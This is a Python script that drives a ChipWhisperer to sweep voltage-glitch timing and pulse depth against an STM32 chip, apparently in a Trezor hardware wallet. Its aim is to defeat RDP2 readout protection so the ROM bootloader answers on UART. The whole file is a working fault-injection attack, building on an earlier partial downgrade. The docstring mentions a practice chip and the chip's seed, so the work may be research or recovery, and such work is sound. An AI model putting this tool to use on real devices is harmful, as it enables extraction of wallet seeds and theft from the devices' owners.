#!/usr/bin/env python
"""glitch2_bootsweep.py - find a glitch window that BOOTS the ST bootloader.

Our land_rdp1 window (ext ~133300) was tuned for "SWD opens" = the debug-enable
latch. But after it lands, the ST system bootloader does NOT come up on UART and
flash stays masked -> the downgrade is PARTIAL (only debug-enable flipped, not
the boot-source / flash-read latches). The UART wiring is confirmed good (stock-
chip validated), so the silence is real: the chip is not entering the bootloader.

This sweep changes the ORACLE from "SWD opens" to "bootloader boots": after each
glitched cold power-up (BOOT0 HIGH), send 0x7F on the FTDI and look for the
bootloader's ACK (0x79) or NACK (0x1F) - either byte means the ROM bootloader is
alive and in its command loop. We sweep a WIDER ext band and several pulse depths
(repeat) because the boot-source latch may be at a different instant / need a
deeper pulse than the debug latch.

No SWD here (UART ACK is the oracle -> faster shots, pure power-cycle).
SAFETY NOTE: BOOT0 is HIGH, but at RDP2 BOOT0-high still forces FLASH boot unless
the glitch downgrades the boot-source latch -> on non-downgraded shots the Trezor
FIRMWARE boots. Practice chip only (known-answer.json). Do NOT run on a chip whose
seed you need.

Env: BS_EXT_MIN(131500) BS_EXT_MAX(134800) BS_STEP(2) BS_DEPTHS(8,11,15,20)
     BS_OFF_MS(200) BS_MAXSHOTS(4000) BS_SETTLE_MS(120) BS_STOP(1)
Run: /home/tdaly/.cwvenv/bin/python glitch2_bootsweep.py
"""
import os, sys, time, csv
from datetime import datetime
import chipwhisperer as cw
from fpb_jg_dump import ser_open, NRST

EXT_MIN = int(os.environ.get('BS_EXT_MIN', 131500))
EXT_MAX = int(os.environ.get('BS_EXT_MAX', 134800))
STEP    = int(os.environ.get('BS_STEP', 2))
DEPTHS  = [int(x) for x in os.environ.get('BS_DEPTHS', '8,11,15,20').split(',')]
OFF_MS  = float(os.environ.get('BS_OFF_MS', 200))
MAXSHOTS = int(os.environ.get('BS_MAXSHOTS', 4000))
SETTLE  = float(os.environ.get('BS_SETTLE_MS', 120)) / 1000.0
STOP    = os.environ.get('BS_STOP', '1') == '1'
ACK, NACK = 0x79, 0x1F


def configure(scope):
    scope.clock.clkgen_freq = 100e6
    for _ in range(30):
        if scope.clock.adc_locked:
            break
        time.sleep(0.2)
    try:
        scope.clock.adc_src = 'clkgen_x1'; scope.clock.reset_adc()
        time.sleep(0.3); scope.adc.timeout = 0.5
    except Exception:
        pass
    scope.adc.samples = 24400; scope.adc.offset = 0
    scope.adc.basic_mode = 'rising_edge'; scope.adc.decimate = 10
    g = scope.glitch
    g.clk_src = 'clkgen'; g.output = 'enable_only'; g.trigger_src = 'ext_single'
    g.width = 40; g.offset = -45; g.repeat = DEPTHS[0]
    scope.io.glitch_lp = True; scope.io.glitch_hp = False
    scope.trigger.triggers = 'tio3'; scope.io.tio3 = 'high_z'
    scope.io.tio1 = True                      # BOOT0 HIGH
    scope.io.tio2 = 'high_z'                  # FTDI TX (sense only)
    setattr(scope.io, NRST, 'high_z')
    scope.io.target_pwr = True; time.sleep(0.3)


def main():
    print('=' * 68, flush=True)
    print('glitch2_bootsweep - oracle = BOOTLOADER BOOTS (UART 0x7F -> ACK/NACK)', flush=True)
    print(f'ext {EXT_MIN}-{EXT_MAX} step {STEP}  depths={DEPTHS}  '
          f'off={OFF_MS:.0f}ms settle={SETTLE*1000:.0f}ms  max={MAXSHOTS}', flush=True)
    print('=' * 68, flush=True)
    scope = cw.scope(); configure(scope)
    g = scope.glitch
    ser = ser_open()
    ser.timeout = float(os.environ.get('BS_SER_TMO_MS', '120')) / 1000.0  # short probe read

    os.makedirs('campaigns', exist_ok=True)
    logp = os.path.join('campaigns', f'bootsweep_{datetime.now():%Y%m%d_%H%M%S}.csv')
    lf = open(logp, 'w', newline=''); lw = csv.writer(lf)
    lw.writerow(['shot', 'ext', 'us', 'depth', 'fired', 'resp_hex', 'result']); lf.flush()

    shot = 0; ntrig = 0; nresp = 0; found = None
    exts = list(range(EXT_MIN, EXT_MAX + 1, STEP))
    try:
        for depth in DEPTHS:
            g.repeat = depth
            for ext in exts:
                if shot >= MAXSHOTS:
                    break
                shot += 1
                setattr(scope.io, NRST, 'high_z')
                scope.io.target_pwr = False; time.sleep(OFF_MS / 1000.0)
                g.ext_offset = ext; scope.arm(); scope.io.target_pwr = True
                fired = False
                try:
                    fired = not scope.capture()   # False return => trigger fired
                except Exception:
                    pass
                if fired:
                    ntrig += 1
                time.sleep(SETTLE)                 # let a booted bootloader reach its cmd loop
                ser.reset_input_buffer(); ser.write(b'\x7f'); ser.flush()
                time.sleep(0.06)
                r = ser.read(2)
                res = 'nolink'
                if r:
                    nresp += 1
                    if (ACK in r) or (NACK in r):
                        res = 'BOOTLOADER'
                        found = (ext, depth, r)
                lw.writerow([shot, ext, round(ext / 100, 2), depth, int(fired),
                             r.hex() if r else '', res]); lf.flush()
                if res == 'BOOTLOADER':
                    print(f'\n[***] BOOTLOADER BOOTED  ext={ext} ({ext/100:.2f}us) '
                          f'depth={depth} resp={r.hex()}  shot#{shot}\n', flush=True)
                    try: os.system("spd-say 'bootloader up' 2>/dev/null &")
                    except Exception: pass
                    if STOP:
                        break
                if shot % 100 == 0:
                    print(f'    ...{shot} shots  trig={ntrig}  anyUARTbyte={nresp}  '
                          f'(depth={depth} ext~{ext})', flush=True)
            if found and STOP:
                break
    finally:
        print(f'[=] done: {shot} shots, {ntrig} fired, {nresp} got a UART byte, '
              f'{"FOUND "+str(found) if found else "no bootloader"} -> {logp}', flush=True)
        try:
            scope.io.glitch_lp = False; scope.io.glitch_hp = False
            if found:
                scope.io.target_pwr = True        # hold the winning state
            else:
                scope.io.target_pwr = False; scope.dis()
        except Exception:
            pass
        lf.close()


if __name__ == '__main__':
    main()
